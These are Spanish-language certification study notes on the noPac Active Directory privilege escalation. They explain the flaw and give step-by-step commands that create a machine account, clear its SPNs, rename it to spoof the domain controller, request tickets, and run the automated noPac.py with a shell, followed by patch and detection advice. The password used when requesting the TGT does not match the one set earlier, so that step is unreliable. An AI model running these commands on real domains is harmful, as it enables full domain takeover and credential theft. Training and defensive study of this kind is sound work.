---
titulo: "noPac (sAMAccountName spoofing): de usuario del dominio a Domain Admin"
tipo: apuntes
certificacion: CPTS
fecha: 2026-12-02
resumen: "Cómo un usuario sin privilegios llega a Domain Admin con noPac (CVE-2021-42278 y CVE-2021-42287): por qué funciona, explotación manual, detección y defensa."
tags: [Active Directory, Kerberos, Escalada de privilegios, DCSync]
---


**noPac**, también conocida como **sAMAccountName spoofing**, es la combinación de dos vulnerabilidades de **Active Directory**: **CVE-2021-42278** y **CVE-2021-42287**. Afecta a los controladores de dominio (AD DS) de cualquier versión de **Windows Server** que no tengan instalados los parches de seguridad de **Microsoft** de noviembre de 2021.
 
Con ella, cualquier usuario del dominio, sin privilegios, consigue un ticket de servicio para el controlador de dominio a nombre de cualquier usuario, incluido **Administrator**. Es decir, el dominio entero.

## Las dos vulnerabilidades
 
- **CVE-2021-42278**: Active Directory no comprobaba que el `sAMAccountName` de una cuenta de equipo terminara en `$`, así que se podía poner a una cuenta de equipo el nombre del DC sin el `$`.
- **CVE-2021-42287**: cuando el KDC no encuentra la cuenta que aparece en un TGT, reintenta la búsqueda añadiendo `$` al nombre. Y como el TGT no guardaba quién lo había pedido, nada impedía que esa cuenta fuera otra.
Juntas, hacen que el KDC confunda una cuenta de equipo creada por nosotros con el propio DC.


## Explicación técnica

La precondición para explotarla es tener una cuenta del dominio y poder escribir en el atributo **sAMAccountName** de una cuenta de equipo. Lo más sencillo es aprovechar el *MAQ* (**MachineAccountQuota**), una capacidad legítima que determina cuántas cuentas de equipo puede unir al dominio un usuario sin privilegios, con una contraseña elegida por él mismo. Por defecto son 10, y lo marca el atributo **ms-DS-MachineAccountQuota** del dominio.
 
Una vez creada la cuenta de equipo, hay que vaciar sus *SPN* (**Service Principal Name**): si no, al renombrarla el DC intenta actualizar los SPN al nombre nuevo (`HOST/DC01`…), que ya son del DC real, y el cambio falla. Después escribimos en el **sAMAccountName** el nombre del DC, sin el símbolo del dólar (`$`) que identifica a las cuentas de equipo. Con ese nombre (DC01, por ejemplo) y la contraseña que le pusimos a la cuenta, pedimos un TGT al KDC y obtenemos un TGT para el cliente DC01 (sin dólar). Hasta aquí todo es un comportamiento esperado y legítimo: una cuenta llamada DC01, sin dólar, no supone ningún riesgo.

Sin embargo, al devolver a la cuenta su nombre original, ya no queda en el dominio ninguna cuenta llamada DC01. En ese momento se lanza el S4U2Self: con el TGT obtenido antes, se pide un ticket de servicio "para uno mismo", pero en nombre de un usuario privilegiado como Administrator. Aquí entran en juego las dos identidades del ticket: el servicio destino lo determina el TGT (que dice DC01), mientras que el usuario suplantado lo indicamos nosotros (Administrator). Como DC01 ya no existe, el KDC reintenta la búsqueda añadiendo `$`, resuelve DC01$ y da por hecho que el S4U2Self lo pide el propio DC. El resultado es un ticket a nombre de Administrator, con su PAC (Domain Admins), cifrado con la clave de la cuenta DC01$, y por eso lo aceptan los servicios del DC.
 
El KDC no detecta el engaño porque, antes del parche, el TGT no incluía el SID del solicitante original, es decir, nada comprobaba que la cuenta detrás del TGT siguiera siendo la misma tras el renombrado. El parche añade ese dato al PAC (PAC_REQUESTOR) y lo valida al emitir el ticket de servicio.

## Comprobación previa
 
Antes de nada, conviene confirmar que el DC es vulnerable y que el usuario puede crear cuentas de equipo:
 
```bash
nxc smb 10.10.10.10 -u usuario -p 'contraseña' -M nopac
nxc ldap 10.10.10.10 -u usuario -p 'contraseña' -M maq
```


## Explotación manual

1. Crear la cuenta de equipo (el MAQ)

```Powershell
impacket-addcomputer 'INLANEFREIGHT.LOCAL/wley:transporter@4' -method SAMR -computer-name 'ATTACK01$' -computer-pass 'Str0ngPass!' -dc-ip 172.16.5.5
```

![Creación de cuenta de equipo ATTACK01$](./images/noPac1.png)

Confirmamos la creación de la cuenta de equipo ATTACK01$

![Verficación de la creación de la cuenta de equipo](./images/noPac2.png)

2. Vaciar los SPNs

```Powershell
bloodyAD --host ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -d INLANEFREIGHT.LOCAL -u wley -p 'transporter@4' set object 'ATTACK01$' servicePrincipalName
```
![Vaciado de SPNs](./images/noPac3.png)

3. Renombrar ATTACK01$ a DC01

```PowerShell
bloodyAD --host ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -d INLANEFREIGHT.LOCAL -u wley -p 'transporter@4' set object 'ATTACK01$' sAMAccountName -v 'DC01'
```

![Modificacion del nombre a DC01](./images/noPac4.png)

Confirmamos el cambio del nombre de la cuenta de equipo

![Verificación del cambio de nombre](./images/noPac5.png)

4. Solicitar TGT con la cuenta de equipo DC01

```Powershell
impacket-getTGT INLANEFREIGHT.LOCAL/DC01:'password1234!' -dc-ip 172.16.5.5
```
![Solicitamos el ticket TGT para la cuenta de equipo DC01](./images/noPac6.png)

5. Volver a poner el nombre de la cuenta de equipo a ATTACK01$

```Powershell
bloodyAD --dc-ip 172.16.5.5 -d INLANEFREIGHT.LOCAL -u 'wley' -p 'transporter@4' set object 'DC01' sAMAccountName -v 'ATTACK01$'
```

![Cambiamos el nombre de la cuenta de equipo a ATTACK01$](./images/noPac7.png)

6. Realizamos un S4U2Self (pedir un "autoticket" TGS en nombre del administrador)

![Solicitamos el autoticket como usuario Administrator y logramos obtener un ticket TGS para la cuenta de dominio](./images/noPac9.png)

7. Verificamos que hemos obtenido un ticket TGS para la cuenta de dominio como usuario Administrator realizando un DCSync y obteniendo el hash de Administrator.

![Verificación de explotación noPac y DCSync](./images/noPac10.png)

## Limpieza
 
Al terminar, borramos la cuenta de equipo. Con el usuario que la creó normalmente no se puede, pero con el hash de Administrator sí:
 
```bash
impacket-addcomputer 'dominio.local/Administrator' -hashes ':<hash NT>' -computer-name 'ATTACK01$' -delete -dc-ip 10.10.10.10
```

## Vía automática
 
[noPac](https://github.com/Ridter/noPac) hace todo el proceso de una vez:
 
```bash
python3 noPac.py 'dominio.local/usuario:contraseña' -dc-ip 10.10.10.10 -dc-host DC01 -shell --impersonate administrator -use-ldap
```

## Defensa y detección
 
- **Parches**: KB5008102 (CVE-2021-42278) y KB5008380 (CVE-2021-42287), de noviembre de 2021.
- **MachineAccountQuota a 0**, y que solo unan equipos al dominio las cuentas con ese permiso delegado.
- **Eventos a vigilar en el DC**: 4741 (se crea una cuenta de equipo), 4742 (se modifica) y 4781 (se cambia el nombre de una cuenta), sobre todo si el nombre nuevo coincide con el de un DC sin el `$`.
